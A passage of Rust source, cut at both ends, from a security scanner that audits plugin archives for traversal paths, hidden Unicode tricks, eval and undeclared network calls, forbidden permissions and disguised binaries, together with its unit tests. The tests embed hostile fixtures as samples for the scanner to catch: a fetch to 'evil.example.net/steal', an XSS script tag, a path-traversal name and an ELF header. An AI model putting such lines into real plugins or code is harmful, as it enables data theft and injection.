    if bytes.len() > MAX_KPK_COMPRESSED_BYTES {
        push_err(
            &mut findings,
            "gate1_archive_bounds",
            None,
            format!("archive exceeds {MAX_KPK_COMPRESSED_BYTES} byte limit"),
        );
        return KpkAuditSummary {
            passed: false,
            manifest: None,
            sha256_hex: sha256,
            file_size_bytes,
            total_uncompressed_bytes: 0,
            entry_count: 0,
            checksums_raw: None,
            signature_hex: None,
            findings,
        };
    }

    let zip = match ZipSliceIndex::parse(bytes) {
        Ok(z) => z,
        Err(e) => {
            push_err(
                &mut findings,
                "gate1_archive_bounds",
                None,
                format!("invalid zip archive: {e}"),
            );
            return KpkAuditSummary {
                passed: false,
                manifest: None,
                sha256_hex: sha256,
                file_size_bytes,
                total_uncompressed_bytes: 0,
                entry_count: 0,
                checksums_raw: None,
                signature_hex: None,
                findings,
            };
        }
    };

    let entries = zip.entries();
    let entry_count = entries.len();
    if entry_count > MAX_KPK_ENTRIES {
        push_err(
            &mut findings,
            "gate1_archive_bounds",
            None,
            format!("archive contains {entry_count} entries (limit {MAX_KPK_ENTRIES})"),
        );
    }

    let mut total_uncompressed: u64 = 0;
    let mut safe_entry_names: Vec<String> = Vec::new();
    for meta in entries {
        if meta.name.ends_with('/') {
            continue;
        }
        if !is_safe_archive_entry_path(&meta.name) {
            push_err(
                &mut findings,
                "gate1_archive_bounds",
                Some(&meta.name),
                "unsafe archive entry path (traversal or absolute path)",
            );
            continue;
        }
        total_uncompressed = total_uncompressed.saturating_add(meta.uncompressed_size);
        safe_entry_names.push(meta.name.clone());
    }
    if total_uncompressed > MAX_KPK_UNCOMPRESSED_BYTES {
        push_err(
            &mut findings,
            "gate1_archive_bounds",
            None,
            format!("uncompressed size {total_uncompressed} exceeds {MAX_KPK_UNCOMPRESSED_BYTES} bytes"),
        );
    }
    let ratio_denom = file_size_bytes.max(1);
    if total_uncompressed > ratio_denom.saturating_mul(MAX_KPK_COMPRESSION_RATIO)
        && total_uncompressed > 1024 * 1024
    {
        push_err(
            &mut findings,
            "gate1_archive_bounds",
            None,
            "archive compression ratio exceeds anti-bomb ceiling",
        );
    }

    // Read all safe entries capped cleanly.
    let mut entry_bytes_map: BTreeMap<String, Vec<u8>> = BTreeMap::new();
    for name in &safe_entry_names {
        match zip.read_entry_capped(name, MAX_KPK_UNCOMPRESSED_BYTES as usize) {
            Ok(data) => {
                entry_bytes_map.insert(name.clone(), data);
            }
            Err(e) => {
                push_err(
                    &mut findings,
                    "gate1_archive_bounds",
                    Some(name),
                    format!("failed to extract entry: {e}"),
                );
            }
        }
    }

    // Gate 4 (parse manifest early so gates 3 & 5 can check trust_tier / declared_domains).
    let manifest: Option<KpkManifest> = match entry_bytes_map.get("manifest.json") {
        Some(raw) => match serde_json::from_slice::<KpkManifest>(raw) {
            Ok(m) => {
                if m.schema_version != 1 {
                    push_err(
                        &mut findings,
                        "gate4_manifest_and_scopes",
                        Some("manifest.json"),
                        format!("unsupported schema_version {}", m.schema_version),
                    );
                }
                if m.host_plugin_api != HOST_PLUGIN_API_VERSION {
                    push_err(
                        &mut findings,
                        "gate4_manifest_and_scopes",
                        Some("manifest.json"),
                        format!(
                            "incompatible host_plugin_api {} (expected {HOST_PLUGIN_API_VERSION})",
                            m.host_plugin_api
                        ),
                    );
                }
                if parse_strict_semver3(&m.version).is_none() {
                    push_err(
                        &mut findings,
                        "gate4_manifest_and_scopes",
                        Some("manifest.json"),
                        format!("version '{}' must be strict 3-segment SemVer X.Y.Z", m.version),
                    );
                }
                if !matches!(m.trust_tier.as_str(), "official" | "verified" | "local_dev") {
                    push_err(
                        &mut findings,
                        "gate4_manifest_and_scopes",
                        Some("manifest.json"),
                        format!("invalid trust_tier '{}'", m.trust_tier),
                    );
                }
                if !is_valid_plugin_id_for_tier(&m.id, &m.trust_tier) {
                    push_err(
                        &mut findings,
                        "gate4_manifest_and_scopes",
                        Some("manifest.json"),
                        format!(
                            "plugin id '{}' is not permitted for trust_tier '{}'",
                            m.id, m.trust_tier
                        ),
                    );
                }
                if !(1..=3).contains(&m.runtime_tier) {
                    push_err(
                        &mut findings,
                        "gate4_manifest_and_scopes",
                        Some("manifest.json"),
                        format!("runtime_tier {} must be 1, 2, or 3", m.runtime_tier),
                    );
                }
                for (idx, slot) in m.slots.iter().enumerate() {
                    validate_slot_ui_entry(slot, idx, &mut findings);
                }
                validate_guide_changelog_and_locales(&m, &entry_bytes_map, &mut findings);
                for (field, val) in [
                    ("repository_url", m.repository_url.as_deref()),
                    ("support_url", m.support_url.as_deref()),
                ] {
                    if let Some(u) = val
                        && !u.is_empty()
                        && (u.len() > 256
                            || !u.starts_with("https://")
                            || u.chars().any(|c| c.is_whitespace() || c.is_control()))
                    {
                        push_err(
                            &mut findings,
                            "gate4_manifest_and_scopes",
                            Some("manifest.json"),
                            format!("{field} must be a valid https:// URL (<= 256 chars)"),
                        );
                    }
                }
                for domain in &m.declared_domains {
                    let clean = domain.trim().to_ascii_lowercase();
                    if is_ssrf_blocked_domain(&clean) {
                        push_err(
                            &mut findings,
                            "gate4_manifest_and_scopes",
                            Some("manifest.json"),
                            format!("blocked or invalid declared_domains entry: '{domain}'"),
                        );
                    }
                }
                for perm in &m.permissions {
                    let trimmed = perm.trim();
                    let lower = trimmed.to_ascii_lowercase();
                    if FORBIDDEN_PERMISSION_PREFIXES
                        .iter()
                        .any(|prefix| lower.starts_with(prefix))
                    {
                        push_err(
                            &mut findings,
                            "gate4_manifest_and_scopes",
                            Some("manifest.json"),
                            format!("permanently forbidden permission requested: '{perm}'"),
                        );
                    } else if !is_valid_capability_scope(trimmed) {
                        push_err(
                            &mut findings,
                            "gate4_manifest_and_scopes",
                            Some("manifest.json"),
                            format!("unknown or invalid capability scope: '{perm}'"),
                        );
                    }
                }
                Some(m)
            }
            Err(e) => {
                push_err(
                    &mut findings,
                    "gate4_manifest_and_scopes",
                    Some("manifest.json"),
                    format!("invalid manifest.json: {e}"),
                );
                None
            }
        },
        None => {
            push_err(
                &mut findings,
                "gate4_manifest_and_scopes",
                None,
                "missing required manifest.json",
            );
            None
        }
    };

    let trust_tier = manifest
        .as_ref()
        .map(|m| m.trust_tier.as_str())
        .unwrap_or("verified");
    let declared_domains: BTreeSet<String> = manifest
        .as_ref()
        .map(|m| {
            m.declared_domains
                .iter()
                .map(|d| d.trim().to_ascii_lowercase())
                .filter(|d| !d.is_empty())
                .collect()
        })
        .unwrap_or_default();

    // Gate 5: Block native binaries and Tier 3 sidecars for non-official packages.
    if trust_tier != "official"
        && let Some(ref m) = manifest
        && m.runtime_tier == 3
    {
        push_err(
            &mut findings,
            "gate5_native_binary_block",
            Some("manifest.json"),
            "third-party packages are forbidden from declaring runtime_tier 3",
        );
    }

    for (name, data) in &entry_bytes_map {
        // Gate 2: Trojan Source Bidi / zero-width scan on UTF-8 text entries.
        if has_extension(name, TEXT_EXTENSIONS)
            && let Ok(text) = std::str::from_utf8(data)
        {
            if text.chars().any(is_trojan_bidi_or_zw) {
                push_err(
                    &mut findings,
                    "gate2_trojan_bidi",
                    Some(name),
                    "forbidden Unicode Bidi control or zero-width character detected",
                );
            }

            // Gate 3: Dynamic eval / Function / undeclared network egress in scripts & HTML.
            if has_extension(name, SCRIPT_EXTENSIONS) {
                if contains_word_call(text, "eval(") || text.contains("new Function(") {
                    push_err(
                        &mut findings,
                        "gate3_dynamic_eval_and_egress",
                        Some(name),
                        "forbidden dynamic code execution (eval / new Function)",
                    );
                }
                for (scheme, host) in extract_url_hosts(text) {
                    if scheme == "http://" || scheme == "ws://" {
                        if host != "localhost" && host != "127.0.0.1" {
                            push_err(
                                &mut findings,
                                "gate3_dynamic_eval_and_egress",
                                Some(name),
                                format!("insecure cleartext egress URL '{scheme}{host}'"),
                            );
                        }
                    } else if !declared_domains.contains(&host) {
                        push_err(
                            &mut findings,
                            "gate3_dynamic_eval_and_egress",
                            Some(name),
                            format!("undeclared egress domain '{host}' (add to declared_domains)"),
                        );
                    }
                }
            }
        }

        // Gate 5: Native binary extension & magic-byte block for non-official uploads.
        if trust_tier != "official" {
            if has_extension(name, NATIVE_BINARY_EXTENSIONS) {
                push_err(
                    &mut findings,
                    "gate5_native_binary_block",
                    Some(name),
                    "native executable/library extension forbidden in third-party package",
                );
            } else if let Some(kind) = has_native_binary_magic(data) {
                push_err(
                    &mut findings,
                    "gate5_native_binary_block",
                    Some(name),
                    format!("disguised native binary header ({kind}) forbidden in third-party package"),
                );
            }
        }
    }

    // Gate 6: CHECKSUMS.sha256 integrity & optional Ed25519 signature verification.
    let checksums_raw = entry_bytes_map.get("CHECKSUMS.sha256").cloned();
    let signature_hex = entry_bytes_map
        .get("SIGNATURE.ed25519")
        .and_then(|b| std::str::from_utf8(b).ok())
        .map(|s| s.trim().to_ascii_lowercase());

    match checksums_raw.as_deref() {
        Some(raw_bytes) => match std::str::from_utf8(raw_bytes) {
            Ok(raw_str) => match parse_checksums_sha256(raw_str) {
                Ok(expected_map) => {
                    for (name, data) in &entry_bytes_map {
                        if name == "CHECKSUMS.sha256" || name == "SIGNATURE.ed25519" {
                            continue;
                        }
                        match expected_map.get(name) {
                            Some(exp_hash) => {
                                let actual_hash = sha256_hex(data);
                                if &actual_hash != exp_hash {
                                    push_err(
                                        &mut findings,
                                        "gate6_checksums_and_signature",
                                        Some(name),
                                        "SHA-256 digest mismatch against CHECKSUMS.sha256",
                                    );
                                }
                            }
                            None => {
                                push_err(
                                    &mut findings,
                                    "gate6_checksums_and_signature",
                                    Some(name),
                                    "archive entry missing from CHECKSUMS.sha256",
                                );
                            }
                        }
                    }
                    for listed in expected_map.keys() {
                        if !entry_bytes_map.contains_key(listed) {
                            push_err(
                                &mut findings,
                                "gate6_checksums_and_signature",
                                Some(listed),
                                "CHECKSUMS.sha256 lists missing archive entry",
                            );
                        }
                    }
                }
                Err(e) => {
                    push_err(
                        &mut findings,
                        "gate6_checksums_and_signature",
                        Some("CHECKSUMS.sha256"),
                        e,
                    );
                }
            },
            Err(_) => {
                push_err(
                    &mut findings,
                    "gate6_checksums_and_signature",
                    Some("CHECKSUMS.sha256"),
                    "CHECKSUMS.sha256 is not valid UTF-8",
                );
            }
        },
        None => {
            push_err(
                &mut findings,
                "gate6_checksums_and_signature",
                None,
                "missing required CHECKSUMS.sha256",
            );
        }
    }

    if let Some(pubkey_hex) = require_signature_pubkey_hex {
        match (checksums_raw.as_deref(), signature_hex.as_deref()) {
            (Some(cs), Some(sig)) => {
                if let Err(e) = verify_ed25519_hex(pubkey_hex, cs, sig) {
                    push_err(
                        &mut findings,
                        "gate6_checksums_and_signature",
                        Some("SIGNATURE.ed25519"),
                        e,
                    );
                }
            }
            (Some(_), None) => {
                push_err(
                    &mut findings,
                    "gate6_checksums_and_signature",
                    None,
                    "missing required SIGNATURE.ed25519",
                );
            }
            _ => {}
        }
    }

    let passed = findings.iter().all(|f| f.severity != "error");
    KpkAuditSummary {
        passed,
        manifest,
        sha256_hex: sha256,
        file_size_bytes,
        total_uncompressed_bytes: total_uncompressed,
        entry_count,
        checksums_raw,
        signature_hex,
        findings,
    }
}

/// Computes standard IEEE CRC-32 checksum (used by deterministic STORED `.kpk` packer).
pub fn crc32_ieee(bytes: &[u8]) -> u32 {
    let mut crc: u32 = 0xFFFF_FFFF;
    for &b in bytes {
        crc ^= b as u32;
        for _ in 0..8 {
            if (crc & 1) != 0 {
                crc = (crc >> 1) ^ 0xEDB8_8320;
            } else {
                crc >>= 1;
            }
        }
    }
    !crc
}

/// Builds a deterministic STORED (method 0) ZIP archive from lexicographically sorted entries.
/// Pure Rust, zero external tools, compatible with `kuku_apk::zip_reader::ZipSliceIndex`.
pub fn build_deterministic_zip_bytes(entries: &[(&str, &[u8])]) -> Vec<u8> {
    let mut sorted: Vec<(&str, &[u8])> = entries.to_vec();
    sorted.sort_by_key(|(name, _)| *name);

    let mut out = Vec::new();
    let mut central = Vec::new();

    for (name, data) in &sorted {
        let name_bytes = name.as_bytes();
        let crc = crc32_ieee(data);
        let size = data.len() as u32;
        let local_offset = out.len() as u32;

        // Local file header (30 bytes + name)
        out.extend_from_slice(&0x0403_4b50u32.to_le_bytes());
        out.extend_from_slice(&20u16.to_le_bytes()); // version needed
        out.extend_from_slice(&0u16.to_le_bytes()); // flags
        out.extend_from_slice(&0u16.to_le_bytes()); // method: STORED
        out.extend_from_slice(&0u16.to_le_bytes()); // mod time
        out.extend_from_slice(&0u16.to_le_bytes()); // mod date
        out.extend_from_slice(&crc.to_le_bytes());
        out.extend_from_slice(&size.to_le_bytes());
        out.extend_from_slice(&size.to_le_bytes());
        out.extend_from_slice(&(name_bytes.len() as u16).to_le_bytes());
        out.extend_from_slice(&0u16.to_le_bytes()); // extra len
        out.extend_from_slice(name_bytes);
        out.extend_from_slice(data);

        // Central directory header (46 bytes + name)
        central.extend_from_slice(&0x0201_4b50u32.to_le_bytes());
        central.extend_from_slice(&20u16.to_le_bytes()); // version made by
        central.extend_from_slice(&20u16.to_le_bytes()); // version needed
        central.extend_from_slice(&0u16.to_le_bytes()); // flags
        central.extend_from_slice(&0u16.to_le_bytes()); // method: STORED
        central.extend_from_slice(&0u16.to_le_bytes()); // mod time
        central.extend_from_slice(&0u16.to_le_bytes()); // mod date
        central.extend_from_slice(&crc.to_le_bytes());
        central.extend_from_slice(&size.to_le_bytes());
        central.extend_from_slice(&size.to_le_bytes());
        central.extend_from_slice(&(name_bytes.len() as u16).to_le_bytes());
        central.extend_from_slice(&0u16.to_le_bytes()); // extra len
        central.extend_from_slice(&0u16.to_le_bytes()); // comment len
        central.extend_from_slice(&0u16.to_le_bytes()); // disk start
        central.extend_from_slice(&0u16.to_le_bytes()); // internal attrs
        central.extend_from_slice(&0u32.to_le_bytes()); // external attrs
        central.extend_from_slice(&local_offset.to_le_bytes());
        central.extend_from_slice(name_bytes);
    }

    let cd_offset = out.len() as u32;
    let cd_size = central.len() as u32;
    out.extend_from_slice(&central);

    // End of central directory (22 bytes)
    let count = sorted.len() as u16;
    out.extend_from_slice(&0x0605_4b50u32.to_le_bytes());
    out.extend_from_slice(&0u16.to_le_bytes()); // disk num
    out.extend_from_slice(&0u16.to_le_bytes()); // cd start disk
    out.extend_from_slice(&count.to_le_bytes());
    out.extend_from_slice(&count.to_le_bytes());
    out.extend_from_slice(&cd_size.to_le_bytes());
    out.extend_from_slice(&cd_offset.to_le_bytes());
    out.extend_from_slice(&0u16.to_le_bytes()); // comment len
    out
}

/// Computes `CHECKSUMS.sha256` text for sorted archive payload entries.
pub fn build_checksums_sha256_text(entries: &[(&str, &[u8])]) -> String {
    let mut sorted: Vec<(&str, &[u8])> = entries
        .iter()
        .copied()
        .filter(|(n, _)| *n != "CHECKSUMS.sha256" && *n != "SIGNATURE.ed25519")
        .collect();
    sorted.sort_by_key(|(name, _)| *name);
    let mut out = String::new();
    for (name, data) in sorted {
        let mut h = Sha256::new();
        h.update(data);
        let digest = h.finalize();
        out.push_str(&kuku_proto::hex_encode(&digest));
        out.push_str("  ");
        out.push_str(name);
        out.push('\n');
    }
    out
}

#[cfg(test)]
mod tests {
    use super::*;
    use ed25519_dalek::{Signer, SigningKey};

    fn sample_manifest_json(id: &str, trust_tier: &str, runtime_tier: u8, domains: &[&str], perms: &[&str]) -> String {
        serde_json::json!({
            "schema_version": 1,
            "id": id,
            "version": "1.0.0",
            "publisher": "alice",
            "trust_tier": trust_tier,
            "runtime_tier": runtime_tier,
            "topology": "controller_only",
            "min_app_semver": "0.1.9",
            "host_plugin_api": 1,
            "supported_platforms": ["windows", "macos", "linux", "web"],
            "category": "ops",
            "license": "AGPL-3.0-only",
            "permissions": perms,
            "declared_domains": domains,
            "slots": [],
            "settings_schema": [],
            "display_name": { "en": "Demo Plugin" },
            "description": { "en": "Demo description" },
            "guide": {
                "summary": { "en": "Demo plugin guide summary." },
                "sections": [
                    {
                        "id": "quick-start",
                        "title": { "en": "Quick Start" },
                        "body": { "en": "Enable the plugin in Plugin Center.\nConfigure options as needed." }
                    }
                ]
            },
            "changelog": [
                {
                    "version": "1.0.0",
                    "date": "2026-12-24",
                    "changes": [
                        { "type": "feat", "text": { "en": "Initial release." } }
                    ]
                }
            ],
            "search_keywords": ["demo"]
        })
        .to_string()
    }

    fn pack_signed(
        payload: &[(&str, &[u8])],
        sk: Option<&SigningKey>,
    ) -> (Vec<u8>, String) {
        let cs = build_checksums_sha256_text(payload);
        let mut all: Vec<(&str, &[u8])> = payload.to_vec();
        all.push(("CHECKSUMS.sha256", cs.as_bytes()));
        let sig_hex = sk.map(|key| kuku_proto::hex_encode(&key.sign(cs.as_bytes()).to_bytes()));
        let sig_ref = sig_hex.as_deref().unwrap_or("");
        if sk.is_some() {
            all.push(("SIGNATURE.ed25519", sig_ref.as_bytes()));
        }
        let zip = build_deterministic_zip_bytes(&all);
        let pk_hex = sk
            .map(|k| kuku_proto::hex_encode(k.verifying_key().as_bytes()))
            .unwrap_or_default();
        (zip, pk_hex)
    }

    #[test]
    fn clean_signed_kpk_passes_all_six_gates() {
        let sk = SigningKey::from_bytes(&[7u8; 32]);
        let manifest = sample_manifest_json(
            "dev.alice.hello",
            "verified",
            2,
            &["api.example.com"],
            &["storage.local", "ui.settings"],
        );
        let js = b"export const run = () => fetch('https://api.example.com/v1/ping');";
        let (zip, pk_hex) = pack_signed(
            &[("manifest.json", manifest.as_bytes()), ("ui/index.js", js)],
            Some(&sk),
        );
        let report = scan_kpk_archive_bytes(&zip, Some(&pk_hex));
        assert!(report.passed, "unexpected findings: {:?}", report.findings);
        assert_eq!(report.manifest.as_ref().unwrap().id, "dev.alice.hello");
    }

    #[test]
    fn rejects_traversal_bidi_eval_undeclared_domain_and_disguised_binary() {
        // Gate 1: path traversal
        let bad_zip = build_deterministic_zip_bytes(&[("../evil.js", b"1")]);
        let r1 = scan_kpk_archive_bytes(&bad_zip, None);
        assert!(!r1.passed);
        assert!(r1.findings.iter().any(|f| f.gate == "gate1_archive_bounds"));

        // Gate 2: Bidi Trojan Source
        let manifest = sample_manifest_json("dev.alice.bidi", "verified", 2, &[], &["storage.local"]);
        let bidi_js = "const x = '\u{202E}evil';".as_bytes();
        let (zip2, _) = pack_signed(
            &[("manifest.json", manifest.as_bytes()), ("ui/a.js", bidi_js)],
            None,
        );
        let r2 = scan_kpk_archive_bytes(&zip2, None);
        assert!(r2.findings.iter().any(|f| f.gate == "gate2_trojan_bidi"));

        // Gate 3: eval() and undeclared https host
        let bad_js = b"eval('1+1'); fetch('https://evil.example.net/steal');";
        let (zip3, _) = pack_signed(
            &[("manifest.json", manifest.as_bytes()), ("ui/b.js", bad_js)],
            None,
        );
        let r3 = scan_kpk_archive_bytes(&zip3, None);
        assert!(r3.findings.iter().filter(|f| f.gate == "gate3_dynamic_eval_and_egress").count() >= 2);

        // Gate 4: namespace hijack & forbidden permission
        let hijack = sample_manifest_json("kuku.fake", "verified", 2, &[], &["e2ee.keys:read"]);
        let (zip4, _) = pack_signed(&[("manifest.json", hijack.as_bytes())], None);
        let r4 = scan_kpk_archive_bytes(&zip4, None);
        assert!(r4.findings.iter().filter(|f| f.gate == "gate4_manifest_and_scopes").count() >= 2);

        // Gate 5: disguised ELF binary
        let (zip5, _) = pack_signed(
            &[("manifest.json", manifest.as_bytes()), ("ui/payload.dat", b"\x7FELF\x02\x01\x01\x00")],
            None,
        );
        let r5 = scan_kpk_archive_bytes(&zip5, None);
        assert!(r5.findings.iter().any(|f| f.gate == "gate5_native_binary_block"));
    }

    #[test]
    fn rejects_tampered_checksum_and_wrong_signature() {
        let sk_good = SigningKey::from_bytes(&[1u8; 32]);
        let sk_bad = SigningKey::from_bytes(&[2u8; 32]);
        let manifest = sample_manifest_json("dev.alice.sig", "verified", 1, &[], &["storage.local"]);
        let (zip, _) = pack_signed(&[("manifest.json", manifest.as_bytes())], Some(&sk_bad));
        let good_pk = kuku_proto::hex_encode(sk_good.verifying_key().as_bytes());
        let r = scan_kpk_archive_bytes(&zip, Some(&good_pk));
        assert!(!r.passed);
        assert!(r.findings.iter().any(|f| f.gate == "gate6_checksums_and_signature"));

        let tampered = build_deterministic_zip_bytes(&[
            ("manifest.json", manifest.as_bytes()),
            ("CHECKSUMS.sha256", b"0000000000000000000000000000000000000000000000000000000000000000  manifest.json\n"),
        ]);
        let r2 = scan_kpk_archive_bytes(&tampered, None);
        assert!(!r2.passed);
        assert!(r2.findings.iter().any(|f| f.gate == "gate6_checksums_and_signature"));
    }

    #[test]
    fn crl_signature_and_version_matching_work() {
        let sk = SigningKey::from_bytes(&[9u8; 32]);
        let items = vec![
            PluginRevocationItem {
                plugin_id: "dev.alice.bad".to_owned(),
                version_range: "<=1.2.3".to_owned(),
                reason_code: "malware".to_owned(),
                public_note_zh: "revoked".to_owned(),
                public_note_en: "revoked".to_owned(),
                issued_at_ms: 100,
            },
            PluginRevocationItem {
                plugin_id: "dev.bob.all".to_owned(),
                version_range: "*".to_owned(),
                reason_code: "policy".to_owned(),
                public_note_zh: "revoked".to_owned(),
                public_note_en: "revoked".to_owned(),
                issued_at_ms: 100,
            },
        ];
        let payload = canonical_revocation_payload(1, 100, &items);
        let sig_hex = kuku_proto::hex_encode(&sk.sign(&payload).to_bytes());
        let crl = SignedPluginRevocationList {
            version: 1,
            issued_at_ms: 100,
            items,
            signature_hex: sig_hex,
        };
        let pk_hex = kuku_proto::hex_encode(sk.verifying_key().as_bytes());
        assert!(verify_revocation_list_signature(&crl, &pk_hex).is_ok());
        assert!(is_plugin_version_revoked(&crl.items, "dev.alice.bad", "1.2.3").is_some());
        assert!(is_plugin_version_revoked(&crl.items, "dev.alice.bad", "1.2.4").is_none());
        assert!(is_plugin_version_revoked(&crl.items, "dev.bob.all", "9.9.9").is_some());
    }

    #[test]
    fn validates_abi_v1_3_slot_ui_and_button_i18n() {
        let good = serde_json::json!({
            "schema_version": 1,
            "id": "dev.alice.uislot",
            "version": "1.0.0",
            "publisher": "alice",
            "trust_tier": "verified",
            "runtime_tier": 2,
            "topology": "controller_only",
            "min_app_semver": "0.1.9",
            "host_plugin_api": 1,
            "supported_platforms": ["macos", "windows"],
            "category": "ops",
            "license": "AGPL-3.0-only",
            "permissions": ["ui.toolbar"],
            "declared_domains": [],
            "slots": [{
                "id": "stage.toolbar",
                "mode": "entry",
                "entry": "ui/index.html",
                "ui": {
                    "label": { "zh-CN": "AI 助手", "en": "AI Assistant" },
                    "short_label": { "zh-CN": "AI", "en": "AI" },
                    "tooltip": { "zh-CN": "打开 AI 悬浮窗", "en": "Open AI floating dock" },
                    "icon": "sparkles",
                    "action": "open_floating"
                }
            }],
            "settings_schema": [],
            "display_name": { "en": "UI Slot", "zh-CN": "槽位插件" },
            "description": { "en": "UI slot test" },
            "guide": {
                "summary": { "en": "UI slot summary." },
                "sections": [{ "id": "usage", "title": { "en": "Usage" }, "body": { "en": "Click the slot button." } }]
            },
            "changelog": [{
                "version": "1.0.0",
                "date": "2026-12-24",
                "changes": [{ "type": "feat", "text": { "en": "Initial release." } }]
            }],
            "search_keywords": ["ui"]
        })
        .to_string();
        let (good_zip, _) = pack_signed(&[("manifest.json", good.as_bytes())], None);
        let good_res = scan_kpk_archive_bytes(&good_zip, None);
        assert!(good_res.passed, "expected pass, got: {:?}", good_res.findings);

        let bad = serde_json::json!({
            "schema_version": 1,
            "id": "dev.alice.badslot",
            "version": "1.0.0",
            "publisher": "alice",
            "trust_tier": "verified",
            "runtime_tier": 2,
            "topology": "controller_only",
            "min_app_semver": "0.1.9",
            "host_plugin_api": 1,
            "supported_platforms": ["macos"],
            "category": "ops",
            "license": "AGPL-3.0-only",
            "permissions": ["ui.toolbar"],
            "declared_domains": [],
            "slots": [{
                "id": "stage.toolbar",
                "ui": {
                    "label": { "en": "<b>This label is way too long for a button</b>" },
                    "icon": "unknown-icon-xyz",
                    "action": "evil_exec"
                }
            }],
            "settings_schema": [],
            "display_name": { "en": "Bad Slot" },
            "description": { "en": "Bad slot test" },
            "search_keywords": ["bad"]
        })
        .to_string();
        let (bad_zip, _) = pack_signed(&[("manifest.json", bad.as_bytes())], None);
        let bad_res = scan_kpk_archive_bytes(&bad_zip, None);
        assert!(!bad_res.passed);
        assert!(bad_res.findings.iter().any(|f| f.message.contains("exceeds")));
        assert!(bad_res.findings.iter().any(|f| f.message.contains("plain text")));
        assert!(bad_res.findings.iter().any(|f| f.message.contains("whitelist")));
        assert!(bad_res.findings.iter().any(|f| f.message.contains("action kind")));
    }

    #[test]
    fn validates_plugin_guide_changelog_and_english_minimum_i18n() {
        let en_only = serde_json::json!({
            "schema_version": 1,
            "id": "dev.alice.enonly",
            "version": "1.0.0",
            "publisher": "alice",
            "trust_tier": "verified",
            "runtime_tier": 2,
            "topology": "controller_only",
            "min_app_semver": "0.1.9",
            "host_plugin_api": 1,
            "supported_platforms": ["macos"],
            "category": "ops",
            "license": "AGPL-3.0-only",
            "permissions": [
                "storage.local",
                "stage.viewport",
                "input.policy:read",
                "input.policy:write",
                "ui.ime",
                "input.speech",
                "ui.hud.layout"
            ],
            "declared_domains": [],
            "slots": [{
                "id": "device.action",
                "ui": { "label": { "en": "Run" } }
            }],
            "settings_schema": [],
            "display_name": { "en": "English Only" },
            "description": { "en": "Minimal English metadata." },
            "i18n": {
                "default_locale": "en",
                "locales_dir": "locales",
                "supported_locales": ["en"]
            },
            "guide": {
                "summary": { "en": "English-only guide summary." },
                "sections": [{
                    "id": "start",
                    "title": { "en": "Start" },
                    "body": { "en": "Line 1\nLine 2" }
                }]
            },
            "changelog": [{
                "version": "1.0.0",
                "date": "2026-12-24",
                "changes": [{ "type": "feat", "text": { "en": "First release." } }]
            }],
            "search_keywords": ["en"]
        })
        .to_string();
        let en_bundle = serde_json::json!({
            "schema_version": 1,
            "locale": "en",
            "display_name": "English Only",
            "messages": { "ok": "OK" }
        })
        .to_string();
        let (ok_zip, _) = pack_signed(
            &[
                ("manifest.json", en_only.as_bytes()),
                ("locales/en.json", en_bundle.as_bytes()),
            ],
            None,
        );
        let ok_res = scan_kpk_archive_bytes(&ok_zip, None);
        assert!(ok_res.passed, "expected English-only plugin to pass: {:?}", ok_res.findings);

        let bad_docs = serde_json::json!({
            "schema_version": 1,
            "id": "dev.alice.baddocs",
            "version": "2.0.0",
            "publisher": "alice",
            "trust_tier": "verified",
            "runtime_tier": 1,
            "topology": "controller_only",
            "min_app_semver": "0.1.9",
            "host_plugin_api": 1,
            "supported_platforms": ["macos"],
            "category": "ops",
            "license": "AGPL-3.0-only",
            "permissions": [],
            "declared_domains": [],
            "slots": [],
            "settings_schema": [],
            "display_name": { "en": "Bad Docs" },
            "description": { "en": "Bad Docs" },
            "guide": {
                "summary": { "en": "<script>xss</script>" },
                "sections": []
            },
            "changelog": [{
                "version": "1.0.0",
                "date": "2026-12-24",
                "changes": [{ "type": "feat", "text": { "en": "Old release." } }]
            }],
            "search_keywords": []
        })
        .to_string();
        let (bad_zip, _) = pack_signed(&[("manifest.json", bad_docs.as_bytes())], None);
        let bad_res = scan_kpk_archive_bytes(&bad_zip, None);
        assert!(!bad_res.passed);
        assert!(bad_res.findings.iter().any(|f| f.message.contains("plain text")));
        assert!(bad_res.findings.iter().any(|f| f.message.contains("1..=12")));
        assert!(bad_res.findings.iter().any(|f| f.message.contains("2.0.0")));
    }

    #[test]
    fn validates_capability_scopes_ssrf_domains_and_setting_field_metadata() {
        assert!(is_ssrf_blocked_domain("localhost"));
        assert!(is_ssrf_blocked_domain("127.0.0.1"));
        assert!(is_ssrf_blocked_domain("10.0.0.1"));
        assert!(is_ssrf_blocked_domain("192.168.1.1"));
        assert!(is_ssrf_blocked_domain("[::1]"));
        assert!(is_ssrf_blocked_domain("service.local"));
        assert!(is_ssrf_blocked_domain("admin.internal"));
        assert!(!is_ssrf_blocked_domain("api.example.com"));
        assert!(!is_ssrf_blocked_domain("*.example.com"));

        assert!(is_valid_capability_scope("storage.local"));
        assert!(is_valid_capability_scope("net.https:api.example.com"));
        assert!(is_valid_capability_scope("net.https:*.example.com"));
        assert!(is_valid_capability_scope("fs.scoped:readwrite"));
        assert!(!is_valid_capability_scope("net.https:127.0.0.1"));
        assert!(!is_valid_capability_scope("unknown.scope:write"));

        let manifest = serde_json::json!({
            "schema_version": 1,
            "id": "dev.alice.schema",
            "version": "1.0.0",
            "publisher": "alice",
            "trust_tier": "verified",
            "runtime_tier": 1,
            "topology": "controller_only",
            "min_app_semver": "0.1.9",
            "host_plugin_api": 1,
            "supported_platforms": ["macos"],
            "category": "ops",
            "license": "MIT",
            "permissions": ["storage.local", "bogus.perm"],
            "declared_domains": ["localhost", "127.0.0.1", "api.internal", "svc.local"],
            "slots": [],
            "settings_schema": [{
                "key": "quality",
                "type": "select",
                "scope": "controller",
                "default": "high",
                "step": 0.5,
                "label": { "en": "Quality" },
                "description": { "en": "Output quality level" },
                "options": [
                    { "value": "low", "label": { "en": "Low" } },
                    { "value": "high", "label": { "en": "High" } }
                ]
            }],
            "display_name": { "en": "Schema" },
            "description": { "en": "Schema" },
            "guide": {
                "summary": { "en": "Summary." },
                "sections": [{ "id": "start", "title": { "en": "Start" }, "body": { "en": "Body." } }]
            },
            "changelog": [{
                "version": "1.0.0",
                "date": "2026-12-24",
                "changes": [{ "type": "feat", "text": { "en": "Init." } }]
            }],
            "search_keywords": []
        })
        .to_string();
        let (zip, _) = pack_signed(&[("manifest.json", manifest.as_bytes())], None);
        let res = scan_kpk_archive_bytes(&zip, None);
        assert!(!res.passed);
        assert!(res.findings.iter().any(|f| f.message.contains("unknown or invalid capability scope")));
        assert!(res.findings.iter().filter(|f| f.message.contains("blocked or invalid declared_domains")).count() >= 4);
        let field = &res.manifest.as_ref().unwrap().settings_schema[0];
        assert_eq!(field.step, Some(0.5));
